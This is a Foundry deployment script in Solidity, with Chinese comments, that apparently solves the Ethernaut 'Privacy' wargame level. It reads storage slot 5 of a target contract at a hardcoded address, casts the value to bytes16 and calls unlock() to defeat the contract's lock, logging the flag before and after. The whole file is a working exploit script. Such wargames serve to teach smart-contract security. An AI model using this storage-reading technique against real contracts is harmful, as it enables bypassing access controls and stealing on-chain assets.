//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import {Script, console} from "forge-std/Script.sol";
import "../../src/Privacy/Privacy.sol";

contract DeployAttackPrivacy is Script {
    function run() public {
        //replace with your instance address
        address payable privacyAddress = payable(
            0xBd8b092A63Fe696d80cc0e4E9f02f4e2c875CaA1
        );

        Privacy privacy = Privacy(privacyAddress);

        bool flag = privacy.locked();
        console.log(
            "before attack, target contract's locked is: ",
            flag ? 1 : 0
        );

        //直接读取合约的存储，效果等同于cast storage
        bytes32 targetSlotdata = vm.load(privacyAddress, bytes32(uint256(5)));

        //强制转换截断高位，保留低位
        bytes16 attackArgument = bytes16(targetSlotdata);

        vm.startBroadcast();

        privacy.unlock(attackArgument);

        flag = privacy.locked();
        console.log(
            "after attack, target contract's locked is: ",
            flag ? 1 : 0
        );

        vm.stopBroadcast();
    }
}
